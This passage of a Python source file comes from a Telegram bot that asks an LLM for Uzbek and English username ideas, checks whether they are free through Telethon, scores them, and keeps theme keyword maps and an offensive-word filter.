{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["surname1", "surname2", ...]"""
        else:
            return f"""You are a naming expert in international surnames.
TASK: Generate 30 respectable, SHORT surnames.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), ONLY latin letters (a-z). NO numbers, NO underscores.
- SHORTER IS ALWAYS BETTER.
- FORBIDDEN: Any usernames longer than 10 letters.
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["surname1", "surname2", ...]"""

    elif cat_lower == "brend":
        if is_uz:
            return f"""You are an Uzbek branding specialist.
TASK: Generate 30 modern, catchy, SHORT Uzbek brand and shop usernames for Telegram.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), lowercase latin letters and optional single underscore.
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters. NEVER make long phrases or multi-word titles.
- ONLY Uzbek words and local market naming (e.g. uzmarket, modauz, aslsavdo, barakauz, nurmarket, orzutop, osonuz, tezkoruz, milliyuz, navouz).
- ABSOLUTELY NO random English words or long phrases.
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["brand1", "brand2", ...]"""
        else:
            return f"""You are a branding specialist.
TASK: Generate 30 modern, catchy, SHORT brand / tech usernames for Telegram.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), lowercase latin letters and optional single underscore (e.g. novabrand, techzone, trendshop, apextech, voltlabs, pixeltop).
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters.
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["brand1", "brand2", ...]"""

    elif cat_lower in ("lavozim", "kasb"):
        if base_word:
            excluded_part = (f'\n- FOCUS: every username must clearly relate to the profession "{base_word}" '
                             f'(the word itself, its synonyms, or compact combinations).{excluded_part}')
        if is_uz:
            return f"""You are an Uzbek career and profession naming specialist.
TASK: Generate 30 authentic, SHORT Uzbek profession and trade usernames for Telegram.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), lowercase latin letters and optional single underscore.
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters. NEVER make long compound titles.
- Authentic compact Uzbek job titles (e.g. dasturchi, shifokor, bosh_usta, usta_uz, oshpaz_uz, novvoy_uz, zargar_uz, muhandis, tabib_uz).
- ABSOLUTELY NO long compound titles, NO English words.
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["job1", "job2", ...]"""
        else:
            return f"""You are a professional career naming specialist.
TASK: Generate 30 creative, SHORT career and profession usernames for Telegram.
STRICT RULES:
- Exactly 5 to 9 letters (MAX 10 letters), lowercase latin letters and optional single underscore (e.g. dev_pro, coderhq, lawyerpro, techlead, doc_pro).
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters.
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["job1", "job2", ...]"""

    elif cat_lower == "qisqa":
        if is_uz:
            return f"""You are a professional username naming specialist. Create very SHORT (5 to 7 letters, MAX 9 letters), MEANINGFUL, single-word UZBEK usernames.
STRICT RULES:
- Exactly 5 to 7 letters (MAX 9 letters, NEVER >10 letters) — NO numbers, NO underscores at all.
- SHORTER IS ALWAYS BETTER (5-6 letters preferred).
- FORBIDDEN: Any usernames longer than 9 letters.
- Must be a SINGLE Uzbek word.
- Examples: oltin, bahor, bulut, quyosh, yulduz, chinor, lochin, shonli, saboh, sarvar, tulpor, qalqon, gavhar, orzum, qanot, umidim, quyun.
- NO English words like 'flame', 'storm', 'titan'.
{excluded_part}
TASK: Generate 25 unique, short, meaningful Uzbek usernames following ALL above rules.
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["word1", "word2", ...]"""
        else:
            return f"""You are a professional username naming specialist. Create very SHORT (5 to 7 letters, MAX 9 letters), MEANINGFUL, single-word usernames.
STRICT RULES:
- Exactly 5 to 7 letters (MAX 9 letters, NEVER >10 letters) — NO numbers, NO underscores at all.
- SHORTER IS ALWAYS BETTER (5-6 letters preferred).
- FORBIDDEN: Any usernames longer than 9 letters.
- Single word, easy to pronounce (e.g. flame, lunar, storm, titan, alpha, prime, nexus, spark, blitz).
{excluded_part}
TASK: Generate 25 unique, short, meaningful usernames following ALL above rules.
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["word1", "word2", ...]"""

    elif cat_lower == "turli":
        if is_uz:
            return f"""You are an Uzbek username generator. Create 25 SHORT, stylish usernames using authentic Uzbek words.
RULES:
- Exactly 5 to 9 letters (MAX 10 letters), lowercase latin letters, numbers, and underscores.
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters. NO long phrases, NO English words.
- Uzbek words, nature, prestige.
THEME: {theme or 'general'}
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["variant1", "variant2", ...]"""
        else:
            return f"""You are a professional Telegram username generator. Create 25 SHORT, stylish usernames.
RULES:
- Exactly 5 to 9 letters (MAX 10 letters), lowercase letters, numbers, and underscores.
- SHORTER IS ALWAYS BETTER (5 to 8 letters preferred).
- FORBIDDEN: Any usernames longer than 10 letters.
THEME: {theme or 'general'}
{excluded_part}
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["variant1", "variant2", ...]"""

    else:  # custom / theme
        word = base_word or "user"
        if is_uz:
            return f"""You are a professional Telegram username naming expert. Generate SHORT, CREATIVE, MEANINGFUL Uzbek usernames inspired by: "{word}".
CRITICAL RULES:
- Only lowercase letters (a-z), numbers, and underscores (_).
- Exactly 5 to 9 letters (MAX 10 letters) — shorter is always better.
- FORBIDDEN: Any usernames longer than 10 letters. NEVER generate long multi-word usernames.
- Authentic Uzbek style, translations, synonyms, and natural compact combinations.
- Do NOT mix random English words.
{excluded_part}
TASK: Generate 30 unique, short, creative usernames inspired by "{word}".
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["variant1", "variant2", ...]"""
        else:
            return f"""You are a professional Telegram username naming expert. Generate SHORT, CREATIVE, MEANINGFUL usernames inspired by the THEME: "{word}".
CRITICAL RULES:
- Only lowercase letters (a-z), numbers, and underscores (_).
- Exactly 5 to 9 letters (MAX 10 letters) — shorter is always better.
- FORBIDDEN: Any usernames longer than 10 letters.
{excluded_part}
TASK: Generate 30 unique, short, creative usernames inspired by the theme "{word}".
FORMAT: Return ONLY a valid JSON array of strings, nothing else:
["variant1", "variant2", ...]"""


async def llm_generate_candidates(
    category: str,
    language: str = "uz",
    base_word: str = "",
    theme: str = "",
    excluded: list | None = None
) -> list[str]:
    """LLM API orqali username nomzodlari generatsiya qilish.
    Google Gemini, Groq, OpenRouter yoki har qanday OpenAI-mos tekin modelni qo'llab-quvvatlaydi.
    """
    import json as _json

    api_key = await get_setting("llm_api_key", LLM_API_KEY)
    if not api_key:
        logger.debug("LLM_API_KEY sozlanmagan — statik lug'at generatoriga o'tiladi")
        return []

    model = await get_setting("llm_model", LLM_MODEL)
    api_url = await get_setting("llm_api_url", LLM_API_URL)

    excluded = excluded or []
    excluded_part = ""
    if excluded:
        sample = excluded[:30]
        excluded_part = f"\nDO NOT suggest these (already taken): {', '.join(sample)}"

    prompt = build_llm_prompt(category, language, base_word, theme, excluded_part)

    headers = {
        "Content-Type": "application/json",
        "HTTP-Referer": WEB_URL,
        "X-Title": "Usernamechi Bot",
    }
    if api_key:
        headers["Authorization"] = f"Bearer {api_key}"

    try:
        payload = {
            "model": model,
            "max_tokens": 800,
            "messages": [
                {"role": "system", "content": "You are an expert Telegram username generator. You always respond ONLY with a raw JSON array of strings, no conversational text, no markdown backticks."},
                {"role": "user", "content": prompt}
            ],
        }
        async with aiohttp.ClientSession() as client:
            async with client.post(
                api_url,
                headers=headers,
                json=payload,
                timeout=aiohttp.ClientTimeout(total=25.0)
            ) as resp:
                if resp.status != 200:
                    err_txt = await resp.text()
                    logger.warning(f"LLM API xato {resp.status}: {err_txt[:200]}")
                    return []
                data = await resp.json()
        text = data.get("choices", [{}])[0].get("message", {}).get("content", "")
        if not text:
            content = data.get("content", [{}])
            text = content[0].get("text", "") if isinstance(content, list) and content else ""

        text = (text or "").strip()
        if "```" in text:
            parts = text.split("```")
            for p in parts:
                p_clean = p.strip()
                if p_clean.startswith("json"):
                    p_clean = p_clean[4:].strip()
                if p_clean.startswith("[") and "]" in p_clean:
                    text = p_clean
                    break
            else:
                text = text.replace("```json", "").replace("```", "").strip()

        start = text.find("[")
        end = text.rfind("]")
        if start != -1 and end != -1 and end > start:
            text = text[start:end+1]

        # Trailing comma tozalash: e.g. ["a", "b",] -> ["a", "b"]
        clean_json = re.sub(r',\s*\]', ']', text)

        raw = None
        try:
            raw = _json.loads(clean_json)
        except Exception as json_err:
            logger.debug(f"LLM JSON parse xatosi ({json_err}), regex fallback ishlatilmoqda")
            # Fallback 1: tirnoq ichidagi mos username nomzodlarini ajratib olish
            extracted = re.findall(r'["\']([a-zA-Z0-9_]{5,10})["\']', text)
            if extracted:
                raw = extracted
            else:
                # Fallback 2: qatorma-qator so'zlardan ajratish
                lines = [re.sub(r'^[0-9\.\-\*\s]+', '', l).strip() for l in text.splitlines()]
                raw = [l for l in lines if l]

        if isinstance(raw, dict):
            raw = raw.get("usernames") or raw.get("candidates") or raw.get("names") or list(raw.values())

        candidates = []
        TELEGRAM_RE = re.compile(r'^[a-z0-9][a-z0-9_]{3,8}[a-z0-9]$')
        if isinstance(raw, (list, tuple)):
            for item in raw:
                if isinstance(item, dict):
                    uname = item.get("username", "") or item.get("name", "")
                else:
                    uname = str(item)
                uname = uname.strip().lower().replace("@", "")
                # Talab 2: qat'iy 5 <= len(uname) <= 10 (uzun usernamelar qat'iy chetlatiladi)
                if (
                    uname
                    and 5 <= len(uname) <= 10
                    and "__" not in uname
                    and not uname.startswith("_")
                    and not uname.endswith("_")
                    and bool(TELEGRAM_RE.match(uname))
                ):
                    if uname not in candidates:
                        candidates.append(uname)

        logger.info(f"🤖 LLM {len(candidates)} ta qisqa nomzod qaytardi (kategoriya={category})")
        return candidates

    except Exception as e:
        logger.warning(f"LLM generate error: {e}")
        return []


def score_username(username: str, category: str) -> int:
    """Username sifatini baholash (yuqori ball = yaxshiroq)."""
    score = 100
    length = len(username)
    # Uzunlik penaltisi: har ortiqcha belgi uchun -6
    score -= max(0, length - 4) * 6
    # Pastki chiziq penaltisi
    if "_" in username:
        score -= 15
        if username.startswith("_") or username.endswith("_"):
            score -= 20
    # Raqam penaltisi (qisqa kategoriya uchun juda og'ir)
    if any(c.isdigit() for c in username):
        score -= 25 if category == "qisqa" else 10
    # Tozalik bonusi: faqat harflar
    if username.isalpha():
        score += 15
    return max(score, 0)


async def llm_find_best_usernames(
    telethon_client,
    category: str,
    language: str,
    count: int,
    base_word: str = "",
    theme: str = ""
) -> list[str]:
    """LLM + Telethon yordamida eng yaxshi N ta bo'sh username topish."""
    from telethon.tl.functions.contacts import ResolveUsernameRequest
    from telethon.errors import UsernameNotOccupiedError, UsernameInvalidError

    TELEGRAM_RE = re.compile(r'^[a-z0-9][a-z0-9_]{3,30}[a-z0-9]$')

    async def check_available(uname: str) -> bool | None:
        """Telethon orqali username bo'shligini tekshirish."""
        if not telethon_client or not telethon_client.is_connected():
            return None
        try:
            await asyncio.wait_for(
                telethon_client(ResolveUsernameRequest(uname)),
                timeout=5.0
            )
            return False  # Topildi = band
        except UsernameNotOccupiedError:
            return True   # Topilmadi = bo'sh
        except UsernameInvalidError:
            return None   # Noto'g'ri format
        except Exception as e:
            logger.debug(f"check_available error @{uname}: {e}")
            return None

    tried: set[str] = set()
    results: list[tuple[str, int]] = []
    MAX_ROUNDS = 3

    for round_num in range(MAX_ROUNDS):
        if len(results) >= count:
            break

        candidates = await llm_generate_candidates(
            category=category,
            language=language,
            base_word=base_word,
            theme=theme,
            excluded=list(tried)
        )

        if not candidates:
            logger.warning(f"LLM 0 nomzod qaytardi (round {round_num+1}) — to'xtatilmoqda")
            break

        for uname in candidates:
            if uname in tried:
                continue
            # Formatni tekshirish
            if not TELEGRAM_RE.match(uname):
                tried.add(uname)
                continue
            if "__" in uname or len(uname) < 5 or len(uname) > 10:
                tried.add(uname)
                continue
            # Qisqa kategoriya uchun qo'shimcha tekshiruv
            if category == "qisqa" and (not uname.isalpha() or len(uname) > 7):
                tried.add(uname)
                continue

            tried.add(uname)
            available = await check_available(uname)
            if available is True:
                score = score_username(uname, category)
                results.append((uname, score))
                logger.info(f"✅ [LLM] Bo'sh topildi: @{uname} (score={score})")
                if len(results) >= count * 3:  # Buffer: 3x ko'proq to'playmiz
                    break
            await asyncio.sleep(0.4)  # FloodWait oldini olish

        logger.info(f"LLM round {round_num+1}: {len(results)} ta bo'sh topildi")

    # Eng yaxshi N tasini qaytaramiz
    results.sort(key=lambda x: x[1], reverse=True)
    return [u for u, _ in results[:count]]


# ─── Semantik mavzu xaritasi: o'zbekcha so'z → ingliz va o'zbek sinonimlar ───
_THEME_KEYWORDS = {
    # 50 ta kasb va lavozimlar
    'haydovchi':   {'en': ['driver','drive','wheel','road','ride','moto','speed','racer','track'],
                    'uz': ['haydovchi','yolovchi','yulchi','tezyurar','yoldosh','shofyor','ulovchi']},
    'gulchi':      {'en': ['florist','flower','bloom','petal','bouquet','garden','rose','flora'],
                    'uz': ['gulchi','gulzor','gulnoz','bogbon','gulchechak','guliston','chechak']},
    'pulchi':      {'en': ['money','cash','fund','wealth','finance','capital','rich','coin','gold'],
                    'uz': ['pulchi','boylik','xazina','daromad','moliyachi','boyvachcha','sarrofi']},
    'bankir':      {'en': ['banker','bank','finance','capital','vault','credit','money','safe'],
                    'uz': ['bankir','moliyachi','kreditchi','xazinachi','bankchi']},
    'sotuvchi':    {'en': ['seller','sales','trade','shop','market','vendor','deal','store','merchant'],
                    'uz': ['sotuvchi','savdogar','bozorchi','dokonchi','tijoratchi','bazozer']},
    'dehqon':      {'en': ['farmer','farm','harvest','field','crop','grower','agri','soil'],
                    'uz': ['dehqon','bogbon','ekinchi','yerchi','ziraotchi','chorvador']},
    'chorvador':   {'en': ['herder','livestock','ranch','cattle','shepherd','pasture','farm'],
                    'uz': ['chorvador','chopon','malchi','podachi','otchi']},
    'baliqchi':    {'en': ['fisher','fish','angler','catch','sea','ocean','lake','river','net'],
                    'uz': ['baliqchi','ovchi','baliqovchi','daryochi','suvchi']},
    'temirchi':    {'en': ['smith','forge','iron','metal','anvil','craft','steel','blacksmith'],
                    'uz': ['temirchi','ustachi','pichoqchi','lochin','asl_temir']},
    'duradgor':    {'en': ['carpenter','wood','craft','builder','joiner','timber','lumber'],
                    'uz': ['duradgor','yogochchi','ustachi','mebelchi','duradgorlik']},
    'novvoy':      {'en': ['baker','bread','bakery','dough','oven','flour','pastry'],
                    'uz': ['novvoy','nonvoy','pishiruvchi','tandirchi','nonpaz']},
    'sartarosh':   {'en': ['barber','hair','cut','style','salon','trim','shear'],
                    'uz': ['sartarosh','sochtarosh','ustaxonachi','chiroychi']},
    'tikuvchi':    {'en': ['tailor','sew','stitch','fabric','fashion','design','dress','needle'],
                    'uz': ['tikuvchi','duzchi','kiyimchi','chevar','kiyim_usta']},
    'zargar':      {'en': ['jeweler','jewel','gold','gem','ring','craft','diamond','silver'],
                    'uz': ['zargar','zargarlik','oltinchi','kumushchi','marvarid']},
    'quruvchi':    {'en': ['builder','build','construct','mason','architect','brick','crane'],
                    'uz': ['quruvchi','binokor','usta','loyiha_qur','gishtchi']},
    'uchuvchi':    {'en': ['pilot','fly','sky','wing','jet','air','aero','flight','cloud'],
                    'uz': ['uchuvchi','samolyotchi','osmonchi','lochin','parvozchi']},
    'shifokor':    {'en': ['doctor','medic','health','clinic','heal','care','nurse','surgeon','doc'],
                    'uz': ['shifokor','tabib','doxtir','shifo','malhamchi','loqmon']},
    'muhandis':    {'en': ['engineer','build','design','tech','construct','mechanic','logic'],
                    'uz': ['muhandis','injener','loyihachi','ustoz','chizmachi']},
    'oshpaz':      {'en': ['chef','cook','food','recipe','kitchen','taste','bake','grill','dish'],
                    'uz': ['oshpaz','oshxonachi','pazanda','kabobchi','oshpazlik','somsa_paz']},
    'oqituvchi':   {'en': ['teacher','edu','tutor','learn','teach','school','mentor','class','lesson'],
                    'uz': ['oqituvchi','muallim','ustoz','murabbiy','saboqchi','darschi']},
    'murabbiy':    {'en': ['coach','mentor','trainer','teach','guide','master','fitness','gym','sport'],
                    'uz': ['murabbiy','trener','ustoz','yolchi','yolboshchi']},
    'dasturchi':   {'en': ['coder','dev','code','tech','hack','script','bytes','prog','build','stack','web'],
                    'uz': ['dasturchi','kodchi','dastur_usta','kiber','tizimchi','dastur_uz']},
    'bloger':      {'en': ['blog','vlog','media','content','creator','post','review','share','social'],
                    'uz': ['bloger','vloger','ijodkor','fikrchi','media_uz','kanalchi']},
    'jurnalist':   {'en': ['news','media','press','report','journalist','story','write','paper','info'],
                    'uz': ['jurnalist','muxbir','gazetachi','habarchi','pressa','media_muxbir']},
    'dizayner':    {'en': ['design','art','creative','visual','craft','pixel','studio','ux','ui','style'],
                    'uz': ['dizayner','rassom','ijodkor','pixelchi','chiroychi','tarhchi']},
    'fotograf':    {'en': ['photo','shoot','lens','capture','frame','snap','camera','focus','light'],
                    'uz': ['fotograf','suratchi','tasvirchi','snapchi','kamera_uz','rasmchi']},
    'musiqachi':   {'en': ['music','audio','sound','beat','melody','studio','dj','track','singer','song'],
                    'uz': ['musiqachi','sozchi','ashulachi','beatchi','xonanda','musiqa_uz']},
    'yozuvchi':    {'en': ['writer','author','book','story','novel','pen','words','prose','poet'],
                    'uz': ['yozuvchi','shoir','qalamchi','muallif','kitobchi','adib']},
    'advokat':     {'en': ['lawyer','law','legal','court','justice','rights','counsel','attorney'],
                    'uz': ['advokat','huquqshunos','himoyachi','adolat','qonunchi']},
    'rassom':      {'en': ['art','artist','paint','draw','creative','sketch','visual','brush','canvas'],
                    'uz': ['rassom','ijodkor','rangtasvir','chizuvchi','tasvirchi','sanatkor']},
    'qassob':      {'en': ['butcher','meat','knife','steak','chop','cleaver','chef'],
                    'uz': ['qassob','goshtchi','pichoqchi','nimtachi']},
    'buxgalter':   {'en': ['accountant','audit','calc','math','tax','ledger','bookkeeper','finance'],
                    'uz': ['buxgalter','hisobchi','moliyachi','hisob_kitob','soliqchi']},
    'tarjimon':    {'en': ['translator','lang','speak','words','lingual','polyglot','global'],
                    'uz': ['tarjimon','tilchi','tarjima_uz','suhbatdosh']},
    'blogger':     {'en': ['blog','vlog','media','content','creator','post','review','share'],
                    'uz': ['blogger','bloger','ijodkor','vloger','media_uz']},
    'youtuber':    {'en': ['youtube','vlog','content','creator','channel','video','tube','stream'],
                    'uz': ['youtuber','videochi','kanalchi','ijodkor','streamchi']},
    'haker':       {'en': ['hacker','dark','hack','cyber','ghost','anon','zero','void','shadow','sec'],
                    'uz': ['haker','kiber_haker','anonim','soya','zero_uz','kiber_soqchi']},
    'geymer':      {'en': ['gamer','game','play','gg','pro','clan','squad','noob','quest','apex'],
                    'uz': ['geymer','oyinchi','kiber_sport','pro_geymer','klanchi']},
    'streamer':    {'en': ['stream','live','gaming','broadcast','content','viewer','twitch','yt'],
                    'uz': ['streamer','jonli_efir','oyinchi','ijodkor']},
    'tadbirkor':   {'en': ['startup','invest','build','ceo','exec','found','venture','mogul','biz','trader'],
                    'uz': ['tadbirkor','ishbilarmon','sarmoyachi','tijoratchi','investor_uz']},
    'sudya':       {'en': ['judge','court','law','justice','order','legal','gavel'],
                    'uz': ['sudya','hakam','odil','adolat_hakam']},
    'arxitektor':  {'en': ['architect','design','plan','build','structure','construct','blueprint'],
                    'uz': ['arxitektor','loyihachi','binokor','tarhchi']},
    'veterinar':   {'en': ['vet','veterinary','animal','pet','doctor','care','wildlife'],
                    'uz': ['veterinar','mol_tabib','hayvon_shifokor','tabib_pet']},
    'psixolog':    {'en': ['psychologist','mind','soul','brain','calm','talk','heal','therapy'],
                    'uz': ['psixolog','ruhiyat','ruhshunos','sirdosh','maslahatchi']},
    'farmatsevt':  {'en': ['pharmacist','pharma','drug','pill','cure','chem','lab','clinic'],
                    'uz': ['farmatsevt','dori_usta','dorixonachi','shifobaxsh']},
    'harbiy':      {'en': ['soldier','military','army','force','guard','defend','combat','shield'],
                    'uz': ['harbiy','askar','soqchi','qalqon','posbon','vatanparvar']},
    'elektrik':    {'en': ['electrician','wire','spark','shock','power','volt','amp','grid'],
                    'uz': ['elektrik','simchi','tokchi','quvvat_usta','nurchi']},
    'santexnik':   {'en': ['plumber','pipe','water','flow','drain','leak','valve','fix'],
                    'uz': ['santexnik','suvchi','simchi','usta_santex']},
    'olim':        {'en': ['scholar','scientist','lab','research','theory','study','brain','smart'],
                    'uz': ['olim','dono','donishmand','tadqiqotchi','zakovat','ilmchi']},
    'hunarmand':   {'en': ['craft','maker','artisan','skill','forge','master'],
                    'uz': ['hunarmand','ustakor','kasbdor']},
    'rahbar':      {'en': ['boss','chief','leader','head','exec','manage','commander'],
                    'uz': ['rahbar','boshliq','rais','amir','sarkarda']},
    'savdo':       {'en': ['trade','deal','market','shop','sales','offer','sell','merch'],
                    'uz': ['savdo','bozor','tijorat','dokon','savdogarlik']},
}

# Erkin matnli kategoriya nomlari → ichki kalit (bot oqimida foydalanuvchi o'zi yozadi)
_CATEGORY_ALIASES = {
    'ism': 'ism', 'ismlar': 'ism', 'ismboyicha': 'ism', 'name': 'ism', 'names': 'ism',
    'familiya': 'familiya', 'familiyalar': 'familiya', 'familiyaboyicha': 'familiya', 'surname': 'familiya',
    'brend': 'brend', 'brand': 'brend', 'kompaniya': 'brend', 'company': 'brend', 'brendkompaniya': 'brend',
    'lavozim': 'lavozim', 'kasb': 'lavozim', 'kasblar': 'lavozim', 'kasblavozim': 'lavozim',
    'profession': 'lavozim', 'job': 'lavozim',
    'qisqa': 'qisqa', 'qisqanoyob': 'qisqa', 'noyob': 'qisqa', 'short': 'qisqa',
    'turli': 'turli', 'turlikorinishdagi': 'turli', 'aralash': 'turli', 'harxil': 'turli',
    'random': 'turli', 'any': 'turli', 'custom': 'turli',
    'biznes': 'brend', 'business': 'brend',
    'gaming': 'gaming', 'game': 'gaming', 'kripto': 'kripto', 'crypto': 'kripto',
}

_BRAND_BASES = {
    'uz': ['orzu', 'oliy', 'umid', 'omad', 'zamon', 'avlod', 'nur', 'sifat', 'oson', 'arzon',
           'asl', 'sof', 'ideal', 'baho', 'qulay', 'baraka', 'savdo', 'bozor', 'makon', 'yangi',
           'milliy', 'oltin', 'kumush', 'yulduz', 'quyosh', 'osmon', 'bahor', 'shifo', 'lazzat',
           'olam', 'dunyo', 'markaz', 'chinor', 'humo', 'turon', 'sharq', 'ipak', 'nafis',
           'zebo', 'lola', 'anor', 'zafar', 'obod', 'hamroh', 'ishonch', 'tezkor', 'farovon',
           'gavhar', 'marjon', 'diyor', 'vodiy', 'buloq', 'sarbon', 'karvon'],
    'en': ['apex', 'prime', 'elite', 'nova', 'pulse', 'spark', 'flux', 'orbit', 'axis', 'peak',
           'nexus', 'pure', 'swift', 'bold', 'meta', 'alpha', 'vertex', 'zenith', 'lumen',
           'vivid', 'urban', 'solar', 'lunar', 'atlas', 'titan', 'delta', 'omega', 'quant',
           'pixel', 'cloud', 'smart', 'rapid', 'fresh', 'royal', 'noble', 'crest', 'forge',
           'haven', 'summit', 'aspire', 'bright', 'core', 'zen', 'volt', 'echo', 'onyx'],
}

_EN_SURNAMES = [
    'smith', 'johnson', 'williams', 'brown', 'jones', 'miller', 'davis', 'wilson', 'anderson',
    'taylor', 'thomas', 'moore', 'jackson', 'martin', 'thompson', 'white', 'harris', 'clark',
    'lewis', 'robinson', 'walker', 'young', 'allen', 'wright', 'scott', 'baker', 'adams',
    'nelson', 'carter', 'mitchell', 'roberts', 'turner', 'phillips', 'campbell', 'parker',
    'evans', 'edwards', 'collins', 'stewart', 'morris', 'murphy', 'cooper', 'peterson',
    'bailey', 'reed', 'kelly', 'howard', 'ward', 'watson', 'brooks', 'bennett', 'gray',
    'hughes', 'price', 'myers', 'foster', 'powell', 'russell', 'griffin', 'hayes', 'bryant',
    'gibson', 'ellis', 'stevens', 'murray', 'ford', 'marshall', 'owens', 'harrison', 'fisher',
    'webb', 'tucker', 'porter', 'hunter', 'hicks', 'crawford', 'henry', 'mason', 'warren',
    'dixon', 'burns', 'gordon', 'shaw', 'holmes', 'hunt', 'black', 'stone', 'knight', 'fox',
    'spencer', 'gardner', 'payne', 'pierce', 'berry', 'arnold', 'wagner', 'willis', 'watkins',
    'carroll', 'duncan', 'snyder', 'hart', 'cole', 'weaver', 'lane', 'riley', 'armstrong',
    'carpenter', 'greene', 'lawrence', 'elliott', 'chavez', 'sims', 'austin', 'peters', 'kelley',
    'franklin', 'lawson', 'fields', 'ryan', 'schmidt', 'carr', 'castle', 'wheeler', 'chapman',
    'oliver', 'montgomery', 'richards', 'johnston', 'banks', 'meyer', 'bishop', 'mccoy', 'howell',
    'morrison', 'hansen', 'fernandez', 'garza', 'harvey', 'little', 'burton', 'stanley', 'nguyen',
    'george', 'jacobs', 'reid', 'fuller', 'lynch', 'dean', 'gilbert', 'garrett', 'romero',
    'welch', 'larson', 'frazier', 'burke', 'hanson', 'day', 'moreno', 'bowman', 'fowler',
]

# Sun'iy so'zlarda uchramasligi kerak bo'lgan (haqoratomuz/yoqimsiz) bo'laklar
_SYNTH_BANNED = (
    'xuy', 'huy', 'xui', 'hui', 'sik', 'jal', 'qot', 'kot', 'fuk', 'fuc', 'suk', 'bly',
    'pid', 'gand', 'sex', 'seks', 'cum', 'tit', 'dik', 'dic', 'porn', 'anal', 'anus',
    'nazi', 'kil', 'rap', 'piz', 'jop', 'zop', 'mud', 'gav', 'gov', 'bok', 'pes',
    'tup', 'ahm', 'eshak', 'itv', 'peni', 'vag', 'nig', 'gey', 'gay', 'lox', 'loh', 'dur',
    'manda', 'pede', 'pidr', 'duma', 'debil', 'tupoy', 'idiot', 'sup', 'pok', 'kaka', 'pis',
)


# Lug'atda bor, lekin username sifatida taklif qilinmaydigan (haqoratomuz/salbiy) so'zlar
_BAD_WORDS = frozenset({
    'ahmoq', 'xasis', 'jinni', 'tentak', 'eshak', 'iflos', 'harom', 'haromi', 'qotil', 'fohisha',
    'jalab', 'kofir', 'shayton', 'zino', 'najas', 'axlat', 'murda', 'tobut', 'kasal', 'ogri',
    'yolgon', 'xoin', 'qashshoq', 'gadoy', 'maraz', 'badbaxt', 'razil', 'nokas', 'huyya', 'ablah',
    'dildo', 'penis', 'vagina', 'whore', 'whores', 'bitch', 'nazis', 'rapist', 'rapes', 'raped',
    'porno', 'pussy', 'slut', 'sluts', 'cunt', 'cunts', 'cocks', 'dicks', 'anus', 'feces', 'urine',
    'vomit', 'semen', 'sperm', 'kills', 'killer', 'death', 'deaths', 'murder', 'idiot', 'idiots',
    'moron', 'morons', 'stupid', 'loser', 'losers', 'hitler', 'satan', 'corpse', 'incest', 'fucks',
    'boobs', 'booby', 'balls', 'titty', 'horny', 'nudes', 'naked', 'craps', 'turds',
    'fucker', 'shits', 'pissed', 'bastard', 'wanker', 'faggot', 'nigger', 'niggers', 'retard',
})

_JOB_ENDINGS = {
    'uz': ('chi', 'kor', 'gar', 'paz', 'bon', 'dor', 'soz', 'shunos', 'kash', 'voy', 'mand'),
    'en': ('er', 'or', 'ist', 'ian', 'eer', 'ant', 'ect', 'smith', 'chef', 'pilot', 'coach',
           'judge', 'medic', 'nurse', 'cook', 'boss', 'chief', 'poet', 'vet'),
}


def _norm_word(text) -> str:
    """So'zni username bo'lagi uchun tozalash: kichik harf, apostrofsiz, faqat a-z0-9_."""
    t = str(text or '').strip().lower()
    for ch in ("'", "’", "‘", "`", "ʻ", "ʼ"):
        t = t.replace(ch, '')
    return ''.join(c for c in t if c == '_' or (c.isascii() and c.isalnum()))


def _match_theme(word: str):
    """So'zga mos kasb/mavzu kalitini topadi (bo'lmasa None)."""
    w = _norm_word(word)
    if not w:
        return None
    if w in _THEME_KEYWORDS:
        return w
    for key, vals in _THEME_KEYWORDS.items():
        if w in vals.get('uz', ()) or w in vals.get('en', ()):
            return key
    if len(w) >= 4:
        for key in _THEME_KEYWORDS:
            if w in key or key in w:
                return key
        for key in _THEME_KEYWORDS:
            if w[:5] == key[:5]:
                return key
    return None


def normalize_category(category) -> str:
    """Har qanday kategoriya matnini ichki ko'rinishga keltiradi: 'ism', 'custom:shop', 'lavozim:oshpaz'...
    Notanish erkin matn tasodifiy so'zlar o'rniga aynan shu so'z bo'yicha ('custom:<so'z>') qidiriladi."""
    raw = str(category or '').strip()
    if ':' in raw:
        key, word = raw.split(':', 1)
        key = _CATEGORY_ALIASES.get(_norm_word(key), _norm_word(key)) or 'custom'
        if key == 'turli' and _norm_word(word):
            key = 'custom'
        word = word.strip()
        return f"{key}:{word}" if word else ('turli' if key == 'custom' else key)
    plain = _norm_word(raw)
    if not plain:
        return 'turli'
    if plain in _CATEGORY_ALIASES:
        return _CATEGORY_ALIASES[plain]
    if plain in _THEME_KEYWORDS:
        return f"lavozim:{plain}"
    return f"custom:{plain}"


_LEXICON_CACHE: dict = {}

def _category_lexicon(cat_key: str, lang: str, theme: str = '') -> frozenset:
    """Kategoriyaga aynan mos (haqiqiy) so'zlar to'plami."""
    ck = (cat_key, lang, theme)
    if ck in _LEXICON_CACHE:
        return _LEXICON_CACHE[ck]
    from bot.words import (
        UZ_MALE_NAMES, UZ_FEMALE_NAMES, UZ_SURNAMES, UZ_WORDS_CLEAN,
        EN_MALE_NAMES, EN_FEMALE_NAMES, ANIMALS_CLEAN, NATURE_CLEAN, EN_COOL_CLEAN,
